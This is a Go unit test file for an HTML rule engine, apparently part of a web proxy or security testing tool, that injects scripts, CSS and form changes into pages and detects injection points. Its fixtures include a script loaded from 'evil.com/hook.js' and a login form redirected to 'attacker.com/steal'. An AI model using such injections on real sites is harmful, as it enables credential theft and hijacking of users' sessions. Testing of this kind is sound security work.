package dom

import (
	"strings"
	"testing"
)

func TestExecuteRuleInjectScript(t *testing.T) {
	html := "<html><head></head><body><p>hello</p></body></html>"
	rule := Rule{
		RuleType: RuleInjectScript,
		Action:   ActionInject,
		Payload:  "alert(1)",
		Position: PositionBody,
		Enabled:  true,
	}

	result, modified := ExecuteRule(html, rule)
	if !modified {
		t.Error("expected modification")
	}
	if !strings.Contains(result, "<script>alert(1)</script>") {
		t.Error("expected script tag in output")
	}
	if !strings.Contains(result, "</body>") {
		t.Error("expected closing body tag")
	}
}

func TestExecuteRuleInjectScriptHead(t *testing.T) {
	html := "<html><head></head><body></body></html>"
	rule := Rule{
		RuleType: RuleInjectScript,
		Payload:  "tracker.js",
		Position: PositionHead,
		Enabled:  true,
	}

	result, modified := ExecuteRule(html, rule)
	if !modified {
		t.Error("expected modification")
	}
	if !strings.Contains(result, "</head>") {
		t.Error("expected head closing tag")
	}
}

func TestExecuteRuleInjectScriptURL(t *testing.T) {
	html := "<html><head></head><body></body></html>"
	rule := Rule{
		RuleType: RuleInjectScript,
		Payload:  "http://evil.com/hook.js",
		Position: PositionHead,
		Enabled:  true,
	}

	result, _ := ExecuteRule(html, rule)
	if !strings.Contains(result, `<script src="http://evil.com/hook.js"></script>`) {
		t.Error("expected script src tag")
	}
}

func TestExecuteRuleInjectScriptStart(t *testing.T) {
	html := `<html><head></head><body class="main"><p>text</p></body></html>`
	rule := Rule{
		RuleType: RuleInjectScript,
		Payload:  "console.log('start')",
		Position: PositionStart,
		Enabled:  true,
	}

	result, modified := ExecuteRule(html, rule)
	if !modified {
		t.Error("expected modification")
	}
	idx := strings.Index(result, "console.log")
	bodyIdx := strings.Index(result, "<body")
	if idx < bodyIdx {
		t.Error("expected script after body tag")
	}
}

func TestExecuteRuleModifyForm(t *testing.T) {
	html := `<form action="/login" method="POST"><input type="text"></form>`
	rule := Rule{
		RuleType: RuleModifyForm,
		Action:   ActionReplaceAction,
		Payload:  "http://attacker.com/steal",
		Enabled:  true,
	}

	result, modified := ExecuteRule(html, rule)
	if !modified {
		t.Error("expected modification")
	}
	if !strings.Contains(result, `action="http://attacker.com/steal"`) {
		t.Errorf("expected modified action, got: %s", result)
	}
}

func TestExecuteRuleReplaceElement(t *testing.T) {
	html := `<div id="target">original content</div>`
	rule := Rule{
		RuleType:    RuleReplaceElement,
		CSSSelector: "#target",
		Payload:     "<div>replaced</div>",
		Enabled:     true,
	}

	result, modified := ExecuteRule(html, rule)
	if !modified {
		t.Error("expected modification")
	}
	if !strings.Contains(result, "replaced") {
		t.Error("expected replaced content")
	}
}

func TestExecuteRuleInjectCSS(t *testing.T) {
	html := "<html><head></head><body></body></html>"
	rule := Rule{
		RuleType: RuleInjectCSS,
		Payload:  "body { display: none; }",
		Enabled:  true,
	}

	result, modified := ExecuteRule(html, rule)
	if !modified {
		t.Error("expected modification")
	}
	if !strings.Contains(result, "<style>body { display: none; }</style>") {
		t.Error("expected style tag")
	}
}

func TestExecuteRuleNoMatch(t *testing.T) {
	html := "no tags here"
	rule := Rule{
		RuleType: RuleInjectScript,
		Payload:  "alert(1)",
		Position: PositionBody,
		Enabled:  true,
	}

	_, modified := ExecuteRule(html, rule)
	if modified {
		t.Error("expected no modification when no matching tags")
	}
}

func TestApplyRules(t *testing.T) {
	html := "<html><head></head><body></body></html>"
	rules := []Rule{
		{Name: "script1", RuleType: RuleInjectScript, Payload: "alert(1)", Position: PositionBody, Enabled: true},
		{Name: "css1", RuleType: RuleInjectCSS, Payload: "body{color:red}", Enabled: true},
	}

	result := ApplyRules(html, "", rules)
	if len(result.Modifications) != 2 {
		t.Errorf("expected 2 modifications, got %d", len(result.Modifications))
	}
}

func TestApplyRulesDisabled(t *testing.T) {
	html := "<html><head></head><body></body></html>"
	rules := []Rule{
		{Name: "disabled", RuleType: RuleInjectScript, Payload: "alert(1)", Position: PositionBody, Enabled: false},
	}

	result := ApplyRules(html, "", rules)
	if len(result.Modifications) != 0 {
		t.Error("expected no modifications for disabled rule")
	}
}

func TestApplyRulesURLFilter(t *testing.T) {
	html := "<html><head></head><body></body></html>"
	rules := []Rule{
		{Name: "scoped", RuleType: RuleInjectScript, Payload: "alert(1)", Position: PositionBody, TargetURLPattern: "example.com", Enabled: true},
	}

	// Should not apply for different URL
	result := ApplyRules(html, "http://other.com", rules)
	if len(result.Modifications) != 0 {
		t.Error("expected no modifications for out-of-scope URL")
	}

	// Should apply for matching URL
	result = ApplyRules(html, "http://example.com/page", rules)
	if len(result.Modifications) != 1 {
		t.Error("expected modification for matching URL")
	}
}

func TestGetPresets(t *testing.T) {
	presets := GetPresets()
	if len(presets) < 5 {
		t.Errorf("expected at least 5 presets, got %d", len(presets))
	}
	for _, p := range presets {
		if p.Name == "" {
			t.Error("expected non-empty preset name")
		}
	}
}

func TestDetectInjectionPointsForms(t *testing.T) {
	body := `<html><body><form action="/submit"><input type="text" name="q"></form></body></html>`
	points := DetectInjectionPoints(body, "")
	found := false
	for _, p := range points {
		if p.Type == "html_form" {
			found = true
		}
	}
	if !found {
		t.Error("expected html_form injection point")
	}
}

func TestDetectInjectionPointsURLParams(t *testing.T) {
	points := DetectInjectionPoints("", "http://example.com?q=test&page=1")
	if len(points) < 2 {
		t.Errorf("expected at least 2 URL param points, got %d", len(points))
	}
}

func TestDetectInjectionPointsSQLError(t *testing.T) {
	body := `Error: SQL syntax error near 'SELECT'`
	points := DetectInjectionPoints(body, "")
	found := false
	for _, p := range points {
		if p.Type == "sql_error_mysql" {
			found = true
		}
	}
	if !found {
		t.Error("expected SQL error detection")
	}
}

func TestDetectInjectionPointsJSSink(t *testing.T) {
	body := `<script>document.write(location.hash)</script>`
	points := DetectInjectionPoints(body, "")
	found := false
	for _, p := range points {
		if p.Type == "js_sink" {
			found = true
		}
	}
	if !found {
		t.Error("expected JS sink detection")
	}
}

func TestDetectInjectionPointsHiddenField(t *testing.T) {
	body := `<input type="hidden" name="csrf" value="abc123">`
	points := DetectInjectionPoints(body, "")
	found := false
	for _, p := range points {
		if p.Type == "hidden_field" {
			found = true
		}
	}
	if !found {
		t.Error("expected hidden field detection")
	}
}

func TestDetectInjectionPointsEmpty(t *testing.T) {
	points := DetectInjectionPoints("", "")
	if len(points) != 0 {
		t.Errorf("expected 0 points for empty input, got %d", len(points))
	}
}
